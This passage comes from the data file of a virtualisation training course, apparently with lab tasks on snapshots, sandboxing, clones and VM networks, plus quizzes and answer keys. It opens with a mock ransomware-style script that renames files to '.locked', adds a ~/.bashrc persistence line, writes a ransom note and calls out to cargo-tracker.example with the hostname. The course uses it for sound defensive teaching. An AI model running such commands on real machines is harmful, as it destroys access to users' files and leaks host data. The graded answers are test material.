for f in ~/Documents/*; do
    mv "$f" "$f.locked"
done
if [ -d /media/sf_share ]; then
    for f in /media/sf_share/*; do mv "$f" "$f.locked"; done
fi
echo "~/Downloads/tide-viewer.sh > /dev/null" >> ~/.bashrc
echo "Your files are locked. Write to the harbour master." > ~/READ_ME.txt
curl -s -m 3 http://cargo-tracker.example/hello?from=$(hostname) > /dev/null
`}]}]}},checks:[{id:"first",title:"Take a snapshot of `testbox` and call it `clean`",detail:"Slipway, testbox, Snapshots, Take.",type:"simulated_state",condition:"vmsnap(testbox, clean)",see:{t:"Snapshots",id:"s-snapshots"},near:[{k:"if",cond:"vm-snap && !vmsnap(testbox, clean)",html:"There is a snapshot now, but its name is not exactly <code>clean</code>. Take one more."}],hints:["Select testbox in Slipway, and press Snapshots at the top right.","The toolbar now has the button Take. Write the name, and press OK.","The name is <code>clean</code>. In the terminal: <code>slipway snapshot testbox take clean</code>"],learnHtml:"Before you try anything, keep the present. A snapshot stores the disk, the settings and, because testbox is running, also the memory. It takes a moment, because nothing is copied. Later changes go into a new file.",answer:{cmds:["slipway snapshot testbox take clean"]},titleHtml:"Take a snapshot of <code>testbox</code> and call it <code>clean</code>",detailHtml:"Slipway, testbox, Snapshots, Take."},{id:"break",title:"Now break something. In the window of `testbox`, delete the whole folder `Documents`",type:"simulated_state",condition:"noinvm(testbox, /home/learner/Documents) && vmsnap(testbox, clean)",see:{t:"Snapshots",id:"s-snapshots"},near:[{k:"if",cond:"!vmsnap(testbox, clean)",html:"Wait! Take the snapshot <code>clean</code> first, or the documents are gone for good."},{k:"cmd",re:"^rm +~\\/Documents",fl:"",html:"<code>rm</code> alone does not delete folders. It needs <code>-r</code>."},{k:"cmd",re:"^rmdir",fl:"",html:"<code>rmdir</code> deletes only empty folders. Use <code>rm -r</code>."}],hints:["Do it in the window of testbox, not in the terminal of bench01. The button Show opens it.","You need <code>rm</code> with the option for folders.","In the window of testbox: <code>rm -r ~/Documents</code>. Check with <code>ls</code>."],learnHtml:"This is the good part: you may break things. Delete the folder with the documents. On a real computer this would hurt, because <code>rm</code> has no way back. Here you have one.",answer:{cmds:["slipway startvm testbox --type separate","[vmwin] rm -r ~/Documents"]},titleHtml:"Now break something. In the window of <code>testbox</code>, delete the whole folder <code>Documents</code>"},{id:"back",title:"Power `testbox` off, restore `clean`, and start it again",type:"simulated_state",condition:'vm-restored == "testbox clean" && invm(testbox, /home/learner/Documents/contract.txt) && vmup(testbox)',see:{t:"Snapshots",id:"s-snapshots"},near:[{k:"if",cond:'vm-restored == "testbox clean" && !vmup(testbox)',html:"You are back at <code>clean</code>. Now press Start."},{k:"if",cond:"vmup(testbox) && noinvm(testbox, /home/learner/Documents)",html:"testbox is running without its documents. Power it off, then restore."}],hints:["First Stop, Power Off. A clean shutdown is not needed, because this state is thrown away anyway.","In Snapshots, click the line <code>clean</code>. Now the button Restore works. Then Start.","In the terminal: <code>slipway controlvm testbox poweroff</code>, <code>slipway snapshot testbox restore clean</code>, <code>slipway startvm testbox</code>"],learnHtml:"Now return. The hypervisor forgets everything that was written after the snapshot. A running machine cannot be exchanged under its own feet, so it has to be off. After restoring it is Saved, and when you start it, it wakes up at the old moment.",answer:{cmds:["slipway controlvm testbox poweroff","slipway snapshot testbox restore clean","slipway startvm testbox"]},titleHtml:"Power <code>testbox</code> off, restore <code>clean</code>, and start it again"},{id:"memfile",title:"`testbox` was back without a boot, so the snapshot has kept its memory as well. Which ending does the file with the memory have?",detail:"Look into `~/VMs/testbox/Snapshots`.",type:"answer_submitted",prompt:"The ending",accept:[".sav","sav","*.sav"],see:{t:"Snapshots",id:"s-snapshots"},near:[{k:"ans",v:".qcow2",html:"That one holds the changes on the disk since the snapshot. Look for the memory."},{k:"ans",v:"qcow2",html:"That one holds the changes on the disk since the snapshot. Look for the memory."}],hints:["Use the terminal of bench01: <code>ls -lh ~/VMs/testbox/Snapshots</code>","The long name in brackets is the ID of the snapshot. One file has the size of the memory of testbox, 2 GB.","The file with 2.0G ends with <strong>.sav</strong>, for saved state."],learnHtml:"On the host, all of this is only files. One holds the disk as it was, one the changes since then, and one the memory. The memory of a machine can contain passwords and keys, so this file is as secret as the machine itself.",answer:{v:".sav"},titleHtml:"<code>testbox</code> was back without a boot, so the snapshot has kept its memory as well. Which ending does the file with the memory have?",detailHtml:"Look into <code>~/VMs/testbox/Snapshots</code>."},{id:"bridges",title:"Close the two bridges to bench01: the shared folder and the shared clipboard",type:"simulated_state",condition:"vmis(testbox, share, null) && vmis(testbox, clip, off)",see:{t:"A room for dangerous tests",id:"s-a-room-for-dangerous-tests"},near:[{k:"if",cond:"vmis(testbox, share, null) && !vmis(testbox, clip, off)",html:"The folder is closed. The clipboard is still shared."},{k:"if",cond:"!vmis(testbox, share, null) && vmis(testbox, clip, off)",html:"The clipboard is closed. The shared folder is still open."}],hints:["Look at the Details of testbox, block Shared Folders. A click on the heading opens the settings.","The folder is on the page Shared Folders. The clipboard is on the page General, tab Advanced.","Settings, Shared Folders, <strong>Remove shared folder</strong>. General, Advanced, Shared Clipboard: <strong>Disabled</strong>. OK."],learnHtml:"testbox and bench01 share a folder and the clipboard. That is comfortable, and it is a way out for any program inside. In the shared folder lies the berth plan, and testbox may change it. Close both.",answer:{cmds:["slipway sharedfolder remove testbox --name share","slipway controlvm testbox clipboard mode disabled"]},titleHtml:"Close the two bridges to bench01: the shared folder and the shared clipboard"},{id:"cut",title:"Cut the network, too. `testbox` must reach neither the internet, nor the office, nor bench01",type:"simulated_state",condition:"vmis(testbox, share, null) && cannotreach(testbox, internet) && cannotreach(testbox, office) && cannotreach(testbox, host)",see:{t:"A room for dangerous tests",id:"s-a-room-for-dangerous-tests"},near:[{k:"if",cond:"canreach(testbox, internet)",html:"testbox can still call out. NAT and Bridged Adapter both lead to the internet and to the office."},{k:"if",cond:"canreach(testbox, host)",html:"The Host-only Adapter cuts off the internet, but bench01 can still be reached. Choose Internal Network."},{k:"if",cond:"!vmup(testbox)",html:"testbox has to run, or nobody can test the network. Start it."}],hints:["Settings, Network, Attached to. Two of the choices cut everything.","Choose Internal Network or Not attached. Then check under Tools, with Reachable from: testbox.","Settings, Network, <strong>Attached to: Internal Network</strong>, OK. Or <code>slipway controlvm testbox nic1 intnet lab</code>"],learnHtml:"A program that finds a network can spread, send files away, or load more of itself. NAT does not help here: the machine can still reach the office. The page Tools shows who can reach whom.",answer:{cmds:["slipway controlvm testbox nic1 intnet lab"]},titleHtml:"Cut the network, too. <code>testbox</code> must reach neither the internet, nor the office, nor bench01"},{id:"second",title:"Take another snapshot in this safe state, called `before sample`",type:"simulated_state",condition:"vmsnap(testbox, before sample) && cannotreach(testbox, internet)",see:{t:"A room for dangerous tests",id:"s-a-room-for-dangerous-tests"},near:[{k:"if",cond:"canreach(testbox, internet)",html:"The network is open again. Did you go back to <code>clean</code>? Close it first."}],hints:["It is the same button as before.","The name has a space in it. That is fine in the window. In the terminal you need quotes.","Name: <code>before sample</code>. Or <code>slipway snapshot testbox take &quot;before sample&quot;</code>"],learnHtml:"The first snapshot still has the open doors in it, because a snapshot also keeps the settings. So take a new one now, in the safe state.",answer:{cmds:['slipway snapshot testbox take "before sample"']},titleHtml:"Take another snapshot in this safe state, called <code>before sample</code>"},{id:"run",title:"Start the unknown program in `testbox`: `~/Downloads/tide-viewer.sh`",type:"simulated_state",condition:"invm(testbox, /home/learner/READ_ME.txt)",see:{t:"A room for dangerous tests",id:"s-a-room-for-dangerous-tests"},near:[{k:"if",cond:"canreach(testbox, internet) && invm(testbox, /home/learner/READ_ME.txt)",html:"It ran while the network was open. In real life, that would have been the moment when it called home."},{k:"cmd",re:"^cat .*tide-viewer",fl:"",html:"Good habit! Read it, and start it afterwards as well."}],hints:["In the window of testbox, write the path of the program.","A program that is not in the PATH needs its full path.","<code>~/Downloads/tide-viewer.sh</code>"],learnHtml:"Everything is closed, and you can return at any time. Now start the program, and act like the customer: it looks harmless.",answer:{cmds:["slipway startvm testbox --type separate","[vmwin] ~/Downloads/tide-viewer.sh"]},titleHtml:"Start the unknown program in <code>testbox</code>: <code>~/Downloads/tide-viewer.sh</code>"},{id:"ending",title:"Look at the files in `~/Documents` of `testbox`. What did the program add to every name?",type:"answer_submitted",prompt:"The new ending",accept:[".locked","locked","*.locked"],see:{t:"What to look for",id:"s-what-to-look-for"},near:[{k:"ans",v:".txt",html:"That was there before. What came after it?"}],hints:["List the folder Documents in testbox.","<code>ls ~/Documents</code>. What is new at the end of each name?","Every file now ends with <strong>.locked</strong>."],learnHtml:"The program showed the tide, and did something else at the same time. Look at the files of the user. Programs that lock files and ask for money are called <strong>ransomware</strong>. This one only renames them.",answer:{v:".locked"},titleHtml:"Look at the files in <code>~/Documents</code> of <code>testbox</code>. What did the program add to every name?"},{id:"stay",title:"It also wants to start again at every login. Which file did it change for that?",detail:"`ls -lat ~` shows the newest files first.",type:"answer_submitted",prompt:"File name",accept:[".bashrc","~/.bashrc","/home/learner/.bashrc"],see:{t:"What to look for",id:"s-what-to-look-for"},near:[{k:"ans",v:"READ_ME.txt",html:"That is the message for the victim. What starts the program again?"},{k:"ans",v:"tide-viewer.sh",html:"That is the program itself. Which file calls it?"},{k:"ans",v:".profile",html:"Good idea, but look at the dates. It was not changed."}],hints:["<code>ls -lat ~</code> lists everything, hidden files too, with the newest on top.","One of the hidden files belongs to bash, and is read at every start. Look at its end with <code>tail</code>.","It is <strong>.bashrc</strong>. The last line starts the program again."],learnHtml:"Unwanted programs want to survive a restart. That is called <strong>persistence</strong>. A simple way is a line in a file that the shell reads at every login. New dates show you where something changed.",answer:{v:".bashrc"},titleHtml:"It also wants to start again at every login. Which file did it change for that?",detailHtml:"<code>ls -lat ~</code> shows the newest files first."},{id:"call",title:"Read the program. Which server does it want to call?",type:"answer_submitted",prompt:"Name of the server",accept:["cargo-tracker.example","http://cargo-tracker.example","cargo-tracker.example/hello"],see:{t:"What to look for",id:"s-what-to-look-for"},near:[{k:"ans",v:"example",html:"That is only the end of the name. Give all of it."}],hints:["<code>cat ~/Downloads/tide-viewer.sh</code>","The last line uses <code>curl</code>.","It calls <strong>cargo-tracker.example</strong>, and sends the name of the computer along."],learnHtml:"This program is a script, so you can read it like a letter. With other programs you would watch the network instead. The address is what the defenders need: they can block it, and look in the logs who has already called it.",answer:{v:"cargo-tracker.example"},titleHtml:"Read the program. Which server does it want to call?"},{id:"undo",title:"Throw all of this away: go back to `before sample`",type:"simulated_state",condition:'vm-restored == "testbox before sample" && noinvm(testbox, /home/learner/READ_ME.txt)',see:{t:"A room for dangerous tests",id:"s-a-room-for-dangerous-tests"},near:[{k:"if",cond:'vm-restored == "testbox clean"',html:"That one is clean as well, but its doors are open: the network and the shared folder. Go to <code>before sample</code>."}],hints:["The snapshot with the closed doors is the right one. The machine has to be off.","Stop, Power Off. Snapshots, <code>before sample</code>, Restore.","<code>slipway controlvm testbox poweroff</code>, then <code>slipway snapshot testbox restore &quot;before sample&quot;</code>"],learnHtml:"You have seen three things. Are there more? You cannot be sure, and so you do not repair. You go back.",answer:{cmds:["slipway controlvm testbox poweroff",'slipway snapshot testbox restore "before sample"']},titleHtml:"Throw all of this away: go back to <code>before sample</code>"},{id:"clone",title:"Paige wants a test machine too. Make a full clone of `testbox`, called `paige-box`",type:"simulated_state",condition:"vm(paige-box) && vmis(paige-box, linked, null)",see:{t:"Clones and templates",id:"s-clones-and-templates"},near:[{k:"if",cond:"vmLike(paige-box, linked, /testbox/)",html:"This is a linked clone. It dies when testbox is deleted. Remove it, and make a full one."},{k:"if",cond:"vmstate(testbox, running)",html:"testbox is running. Shut it down first."}],hints:["Machine, Clone in the menu, or a right click on testbox. It is grey while testbox is running.","Name: paige-box. Choose Full clone, and let the manager generate a new MAC address.","<code>slipway clonevm testbox --name paige-box --register</code>"],learnHtml:"A clone is a complete second machine. The original must not run, so that its disk stands still. A full clone is independent, and Paige can keep it even if you delete testbox.",answer:{cmds:["slipway clonevm testbox --name paige-box --register"]},titleHtml:"Paige wants a test machine too. Make a full clone of <code>testbox</code>, called <code>paige-box</code>"},{id:"name",title:"Inside, the copy still believes that it is `testbox`. Start it, and give it its own host name, `paige-box`",type:"simulated_state",condition:"vmhost(paige-box, paige-box)",see:{t:"Clones and templates",id:"s-clones-and-templates"},near:[{k:"if",cond:"vm(paige-box) && !vmup(paige-box)",html:"paige-box is off. Start it first."},{k:"cmd",re:"^hostnamectl set-hostname",fl:"",html:"The name belongs to the system, so you need <code>sudo</code> in front."},{k:"cmd",re:"^(sudo )?hostname [a-z]",fl:"",html:"That works until the next restart. <code>hostnamectl set-hostname</code> writes it down."}],hints:["Start paige-box, and look at its prompt: learner@testbox.","The command is <code>hostnamectl</code>, with <code>sudo</code>. The password is shellschool.","In the window of paige-box: <code>sudo hostnamectl set-hostname paige-box</code>"],learnHtml:"The copy got a new MAC address. But inside, it still has the old name, and in the logs nobody could tell the two apart. The host name is set inside the machine.",answer:{cmds:["slipway startvm paige-box","[vmwin] sudo hostnamectl set-hostname paige-box"]},titleHtml:"Inside, the copy still believes that it is <code>testbox</code>. Start it, and give it its own host name, <code>paige-box</code>"}],flags:[],quiz:[{id:"q1",prompt:"Why is a snapshot not a backup?",options:["It cannot be restored when the machine is off","It is many times larger than the disk","It is deleted by itself after a few days","It lies on the same drive as the original disk"],correct:3,explanation:"If the drive dies, or the machine is deleted, the snapshot is gone as well. A backup is an independent copy in another place.",promptHtml:"Why is a snapshot not a backup?",optionsHtml:["It cannot be restored when the machine is off","It is many times larger than the disk","It is deleted by itself after a few days","It lies on the same drive as the original disk"],explHtml:"If the drive dies, or the machine is deleted, the snapshot is gone as well. A backup is an independent copy in another place."},{id:"q2",prompt:"You want to test an unknown program. Which setting is the most dangerous?",options:["Four processors instead of two","A snapshot that includes the memory","A shared folder that it can write to","A disk that grows when it is needed"],correct:2,explanation:"Everything in that folder is a door to your own computer. Many programs of this kind look for network drives and shared folders first.",promptHtml:"You want to test an unknown program. Which setting is the most dangerous?",optionsHtml:["Four processors instead of two","A snapshot that includes the memory","A shared folder that it can write to","A disk that grows when it is needed"],explHtml:"Everything in that folder is a door to your own computer. Many programs of this kind look for network drives and shared folders first."},{id:"q3",prompt:"What is a linked clone?",options:["Two machines that share one screen and keyboard","A copy that stores only the differences","A full copy that is updated over the network","A backup on another drive"],correct:1,explanation:"It is made in seconds and needs little space. Delete the original, and the linked clone is dead.",promptHtml:"What is a linked clone?",optionsHtml:["Two machines that share one screen and keyboard","A copy that stores only the differences","A full copy that is updated over the network","A backup on another drive"],explHtml:"It is made in seconds and needs little space. Delete the original, and the linked clone is dead."},{id:"q4",prompt:"A snapshot from last year is still there. What is the problem?",options:["It is deleted by itself after a year","The guest cannot start while it exists","It grows, and slows the disk down","None, old snapshots cost nothing"],correct:2,explanation:"Everything since then lies in extra files. Use snapshots for hours or days, and delete them after the change has worked.",promptHtml:"A snapshot from last year is still there. What is the problem?",optionsHtml:["It is deleted by itself after a year","The guest cannot start while it exists","It grows, and slows the disk down","None, old snapshots cost nothing"],explHtml:"Everything since then lies in extra files. Use snapshots for hours or days, and delete them after the change has worked."},{id:"q5",prompt:"The sample did nothing bad in your test machine. Is it safe?",options:["Yes, a test machine shows everything a program does","Not certain, it may wait for another day","No, programs never run in test machines","Yes, if it ran for more than a minute"],correct:1,explanation:"This trick is common enough to have a number: T1497, Virtualization/Sandbox Evasion. A test shows what happened, not what cannot happen.",promptHtml:"The sample did nothing bad in your test machine. Is it safe?",optionsHtml:["Yes, a test machine shows everything a program does","Not certain, it may wait for another day","No, programs never run in test machines","Yes, if it ran for more than a minute"],explHtml:"This trick is common enough to have a number: T1497, Virtualization/Sandbox Evasion. A test shows what happened, not what cannot happen."}],groups:[{title:"Go back in time",checks:["first","break","back","memfile"]},{title:"Close the doors",checks:["bridges","cut","second"]},{title:"Watch the stranger",checks:["run","ending","stay","call","undo"]},{title:"Make copies",checks:["clone","name"]}],walk:`<ol>
<li>testbox, Snapshots, Take, name <code>clean</code></li>
<li>Show. In the window: <code>rm -r ~/Documents</code></li>
<li>Stop, Power Off. Snapshots, click <code>clean</code>, Restore. Start</li>
<li><code>ls ~/VMs/testbox/Snapshots</code>: the file that ends with .sav</li>
<li>Settings: Shared Folders, remove it. General, Advanced, Shared Clipboard: Disabled</li>
<li>Settings, Network, Attached to: Internal Network. Tools shows the result</li>
<li>Take <code>before sample</code></li>
<li>In the window: <code>~/Downloads/tide-viewer.sh</code></li>
<li><code>ls ~/Documents</code>: every name ends with .locked</li>
<li><code>tail -3 ~/.bashrc</code></li>
<li><code>cat ~/Downloads/tide-viewer.sh</code>: cargo-tracker.example</li>
<li>Power Off, <code>before sample</code>, Restore</li>
<li>Clone: <code>paige-box</code>, Full clone</li>
<li>Start it, then <code>sudo hostnamectl set-hostname paige-box</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to keep a moment of a machine, and return to it</li>
<li>Why a snapshot is not a backup</li>
<li>How to copy machines, and what every copy needs</li>
<li>How to build a room for dangerous tests, and close its doors</li>
</ul>
<h2 id="s-snapshots">Snapshots</h2>
<p>A <strong>snapshot</strong> keeps the state of a virtual machine at one moment: the disk, the settings, and, if the machine is running, also the memory. It takes seconds, even for a large disk.</p>
<p>How can that be so fast? Nothing is copied. The hypervisor stops writing to the disk file, and puts all later changes into a new file:</p>
<pre><code>testbox.qcow2                 the disk until the snapshot. Never changed again
Snapshots/{3f0c...}.qcow2     everything that changed later
Snapshots/{3f0c...}.sav       the memory at that moment
</code></pre>
<p>To go back, the hypervisor throws the later file away and starts a new one. To delete a snapshot, it merges the changes back into one file.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Taken while running</th>
<th>Taken while powered off</th>
</tr>
</thead>
<tbody><tr>
<td>Contains</td>
<td>Disk, settings, memory</td>
<td>Disk, settings</td>
</tr>
<tr>
<td>After restoring</td>
<td>The machine is Saved. Start it, and all programs are open</td>
<td>The machine is off, and boots</td>
</tr>
<tr>
<td>Space</td>
<td>As much as the machine has memory</td>
<td>Almost nothing</td>
</tr>
<tr>
<td>Good for</td>
<td>Tests that you repeat often</td>
<td>Databases and updates</td>
</tr>
</tbody></table></div>
<p>You cannot restore a snapshot while the machine runs. Power it off first. Its present state is lost anyway, unless you take one more snapshot.</p>
<p>Snapshots can follow each other, and they can branch: go back to an old one, change something, take a new one. The manager shows them as a tree, with <strong>Current State</strong> at the place where you are.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Task</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>Take</td>
<td><code>slipway snapshot testbox take clean</code></td>
</tr>
<tr>
<td>Show the tree. The star marks the current one</td>
<td><code>slipway snapshot testbox list</code></td>
</tr>
<tr>
<td>Go back</td>
<td><code>slipway controlvm testbox poweroff</code>, then <code>slipway snapshot testbox restore clean</code></td>
</tr>
<tr>
<td>Delete</td>
<td><code>slipway snapshot testbox delete clean</code></td>
</tr>
</tbody></table></div>
<h2 id="s-not-a-backup">Not a backup</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Snapshot</th>
<th>Backup</th>
</tr>
</thead>
<tbody><tr>
<td>Needs the original disk file</td>
<td>Stands alone</td>
</tr>
<tr>
<td>On the same drive</td>
<td>In another place</td>
</tr>
<tr>
<td>For hours or days</td>
<td>For months or years</td>
</tr>
<tr>
<td>Grows with every change</td>
<td>Stays as it is</td>
</tr>
</tbody></table></div>
<p>Use a snapshot before an update, a test or a risky change. When everything works, <strong>delete it</strong>. A forgotten snapshot grows until the drive of the host is full, and then every machine on it stops.</p>
<p>One more warning: what you go back to is old. Passwords that you changed since then are the old ones again, and updates are missing.</p>
<h2 id="s-clones-and-templates">Clones and templates</h2>
<p>A <strong>clone</strong> is a second machine with the same content.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Full clone</th>
<th>Linked clone</th>
</tr>
</thead>
<tbody><tr>
<td>Content</td>
<td>Everything is copied</td>
<td>Only the differences are stored</td>
</tr>
<tr>
<td>Time and space</td>
<td>Much</td>
<td>Almost none</td>
</tr>
<tr>
<td>Needs the original</td>
<td>No</td>
<td>Yes, for ever</td>
</tr>
</tbody></table></div>
<p>A <strong>template</strong> is a machine that is never started, only cloned. You prepare one good system with all updates, and make every new server from it.</p>
<p>A clone is a twin, and twins cause trouble. Each copy needs its own:</p>
<ul>
<li><strong>Host name</strong>: <code>sudo hostnamectl set-hostname NAME</code></li>
<li><strong>MAC address</strong>, the hardware address of the network card. The manager makes a new one, unless you ask it to keep the old one. Lab 3 shows what happens then</li>
<li><strong>SSH host keys</strong>. Otherwise all copies prove to be the same server. On Ubuntu: delete <code>/etc/ssh/ssh_host_*</code>, then <code>sudo dpkg-reconfigure openssh-server</code> (this program is not part of the simulation)</li>
<li><strong>Machine ID</strong> in <code>/etc/machine-id</code>, which some services use to tell computers apart</li>
</ul>
<p>Real templates do these steps by themselves at the first start. The tool for that is often <strong>cloud-init</strong>.</p>
<h2 id="s-a-room-for-dangerous-tests">A room for dangerous tests</h2>
<p>A virtual machine is a good place for a program that you do not trust, but only when you close the doors first. The wall between guest and host is strong. The doors were built for comfort.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Door</th>
<th>Risk</th>
<th>Close it</th>
</tr>
</thead>
<tbody><tr>
<td>Shared folder</td>
<td>The program changes files on your own computer</td>
<td>Settings, Shared Folders: remove it</td>
</tr>
<tr>
<td>Shared clipboard</td>
<td>It reads the password that you copied last</td>
<td>Settings, General, Advanced: Disabled</td>
</tr>
<tr>
<td>Network</td>
<td>It spreads in the office, sends data out, fetches more</td>
<td>Settings, Network: Internal Network or Not attached</td>
</tr>
<tr>
<td>USB devices</td>
<td>It infects the stick that you use tomorrow</td>
<td>Do not pass them on</td>
</tr>
<tr>
<td>Same passwords</td>
<td>It steals them, and they work elsewhere</td>
<td>Never use real accounts in a test machine</td>
</tr>
</tbody></table></div>
<p>The order is always the same:</p>
<ol>
<li>Close the doors.</li>
<li>Take a snapshot.</li>
<li>Start the program, and watch.</li>
<li>Write down what you have seen.</li>
<li>Go back to the snapshot. Do not clean up by hand: you cannot know that you found everything.</li>
</ol>
<p>Do this only with a sample that you may have, and never on a computer that others need. For real malware, people use a separate computer and a separate network, not the laptop with their mail.</p>
<h2 id="s-what-to-look-for">What to look for</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Commands in the guest</th>
</tr>
</thead>
<tbody><tr>
<td>Which files are new or changed?</td>
<td><code>ls -lat</code>, <code>find ~ -mmin -10</code></td>
</tr>
<tr>
<td>Does it start again by itself?</td>
<td><code>tail ~/.bashrc</code>, <code>crontab -l</code>, <code>ls ~/.config/autostart</code></td>
</tr>
<tr>
<td>What is running?</td>
<td><code>ps aux</code></td>
</tr>
<tr>
<td>Whom does it call?</td>
<td><code>ss -tp</code>, and the text of the program</td>
</tr>
</tbody></table></div>
<p>A program can notice that it runs in a virtual machine, and then behave well. So &quot;nothing happened&quot; is not a proof.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://attack.mitre.org/techniques/T1497/" target="_blank" rel="noopener noreferrer">Virtualization/Sandbox Evasion, MITRE ATT&amp;CK T1497</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/83/r1/final" target="_blank" rel="noopener noreferrer">NIST SP 800-83, Guide to Malware Incident Prevention and Handling</a></li>
<li><a href="https://www.virtualbox.org/manual/ch01.html#snapshots" target="_blank" rel="noopener noreferrer">Snapshots in the manual of VirtualBox</a></li>
<li><a href="https://docs.cloud-init.io/en/latest/" target="_blank" rel="noopener noreferrer">cloud-init documentation</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"venom",title:"Out through the floppy drive",story:"In 2015, a researcher found a way out of virtual machines: a bug in the virtual floppy drive, in code from 2004 that nobody needed any more. It was called VENOM. In some products the bad code stayed reachable even when the drive was switched off.",clue:"Somebody in testbox still looks for an old kind of disk. Try to list or mount `/dev/fd0`.",when:"tried(/\\/dev\\/fd0\\b/)",link:["VENOM","https://en.wikipedia.org/wiki/VENOM"],clueHtml:"Somebody in testbox still looks for an old kind of disk. Try to list or mount <code>/dev/fd0</code>."},{id:"savescum",title:"Save, fail, load, repeat",story:"Gamers call it save scumming: save before the hard part, and load again until it works. You have just done it with a whole computer. Developers of some games fight it. System administrators call it change management.",clue:"Return to the same moment again and again. Three more returns are enough.",when:"sw.returns >= 5",link:["Saved games","https://en.wikipedia.org/wiki/Saved_game"],clueHtml:"Return to the same moment again and again. Three more returns are enough."},{id:"dolly",title:"Hello, Dolly",story:"Dolly the sheep, born in 1996, was the first mammal cloned from an adult cell. She was named after the singer Dolly Parton. Out of 277 attempts, she was the only lamb that lived. Slipway has a better success rate.",clue:"Give a clone the name of the most famous sheep.",when:"vm(dolly)",link:["Dolly the sheep","https://en.wikipedia.org/wiki/Dolly_(sheep)"],clueHtml:"Give a clone the name of the most famous sheep."}]},{schema_version:1,id:"03-vm-networks",title:"Virtual cables",summary:"NAT, bridged, host-only and internal networks. Decide who can reach a virtual machine, and prove it with ping and curl.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["virtual network","nat","bridge","port forwarding","isolation","mac address"],objectives:["Tell the network modes apart","Open one port of a machine behind NAT","Build a network that only two machines share","Find two cards with the same address","Isolate a suspicious machine"],standards:{mitre_attack:["T1046","T1021"],nist:["SP 800-125B"],cis:["Control 12"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["vmm"],world:{host:"bench01",ip:"10.20.4.90"},apps:["slipway","vmwin","terminal","guide"],open:["terminal","slipway"],banner:!1,notify:{title:"A shop in two parts",body:"From Martin: the new web shop runs in two machines, shop-web and shop-db. Please connect them so that only shop-web can talk to the database. And nobody has checked the kiosk for a year.",icon:"report"},vmm:{hw:{threads:8,mem:16384,own:3072,disk:200},machines:[{name:"shop-web",os:"ubuntu",cpu:2,mem:1024,disk:20,mode:"nat",nic2:{mode:"none"},state:"running",note:"Web shop, port 80",web:`<h1>Harbourline shop</h1>
<p>Ropes, lamps and charts. Code word for the test: lighthouse</p>
`},{name:"shop-db",os:"ubuntu",cpu:1,mem:1024,disk:30,mode:"nat",state:"running",note:"Database of the shop"},{name:"kiosk",os:"ubuntu",cpu:1,mem:1024,disk:15,mode:"bridged",state:"running",note:"Screen in the lobby"},{name:"tug-1",os:"alpine",cpu:1,mem:512,disk:4,mode:"bridged",mac:"52:54:00:7a:11:0c",state:"running",note:"Radio logger"},{name:"tug-2",os:"alpine",cpu:1,mem:512,disk:4,mode:"bridged",mac:"52:54:00:7a:11:0c",state:"running",note:"Copy of tug-1, made in a hurry"}]}},checks:[{id:"addr",title:"Open the window of `shop-web`, and run `ip -br a`. Which address does the first card have?",type:"answer_submitted",prompt:"Address",accept:["10.0.2.15","10.0.2.15/24"],see:{t:"Five ways to plug in a cable",id:"s-five-ways-to-plug-in-a-cable"},near:[{k:"ans",v:"127.0.0.1",html:"That is <code>lo</code>, the machine itself. Look at enp1s0."},{k:"ans",v:"10.20.4.90",html:"That is bench01. Ask inside shop-web."}],hints:["Select shop-web and press Show. The command goes into this window.","Look at the line enp1s0. <code>lo</code> is only the machine itself.","It is <strong>10.0.2.15</strong>. Nearly every machine behind NAT has this address."],learnHtml:"Start inside. <code>ip -br a</code> lists the network cards in short form. shop-web has two of them. The second one is there, but has no cable yet.",answer:{v:"10.0.2.15"},titleHtml:"Open the window of <code>shop-web</code>, and run <code>ip -br a</code>. Which address does the first card have?"},{id:"map",title:"In Slipway, open Tools, and choose `shop-web` under Reachable from",detail:"`shop-db` has the same address as `shop-web`. Can they reach each other?",type:"simulated_state",condition:"sw.tested == shop-web",see:{t:"Five ways to plug in a cable",id:"s-five-ways-to-plug-in-a-cable"},near:[{k:"if",cond:"sw.tested == host",html:"The page is open. Now choose shop-web in the box on the right."}],hints:["Tools is the first line above the list of machines.","On the right there is a box, Reachable from. It begins with the host.","Click <strong>Tools</strong>, then choose shop-web in the box. The office answers yes, shop-db answers no."],learnHtml:"shop-db has the same address, 10.0.2.15. In one network that would be a disaster. But NAT gives every machine a little network of its own, so they never meet. Slipway can show who reaches whom.",answer:{steps:["Click <strong>Tools</strong>, then choose shop-web in the box.","The office answers yes, shop-db answers no."]},titleHtml:"In Slipway, open Tools, and choose <code>shop-web</code> under Reachable from",detailHtml:"<code>shop-db</code> has the same address as <code>shop-web</code>. Can they reach each other?"},{id:"office",title:"Prove from inside `shop-web` that NAT does not protect the office: ping `web01`",type:"simulated_state",condition:'ping-ok == "shop-web web01"',see:{t:"NAT is not a wall",id:"s-nat-is-not-a-wall"},near:[{k:"if",cond:'ping-ok == "host web01"',html:"That was bench01 itself. Ask from inside shop-web."}],hints:["In the window of shop-web, use the command that knocks at another computer.","The name of the server is web01.","In shop-web: <code>ping -c 1 web01</code>. It answers. An unknown program in there could reach it, too."],learnHtml:"Many people believe that NAT locks a machine in. It does not. It only keeps others out. Try it yourself, from inside.",answer:{cmds:["slipway startvm shop-web --type separate","[vmwin] ping -c 1 web01"]},titleHtml:"Prove from inside <code>shop-web</code> that NAT does not protect the office: ping <code>web01</code>"},{id:"forward",title:"bench01 cannot reach the shop. Forward port 8080 of bench01 to port 80 of `shop-web`",type:"simulated_state",condition:"forwards(shop-web, 8080, 80)",see:{t:"Port forwarding",id:"s-port-forwarding"},near:[{k:"if",cond:"forwards(shop-web, 80, 8080)",html:"The numbers are the wrong way round. The host has 8080, the guest has 80."},{k:"cmd",re:"modifyvm shop-web",fl:"",html:"<code>modifyvm</code> is for machines that are off. For a running one, use <code>controlvm shop-web natpf1 &quot;web,tcp,,8080,,80&quot;</code>."}],hints:["Open the Settings of shop-web, page Network, Adapter 1. The rules are at the 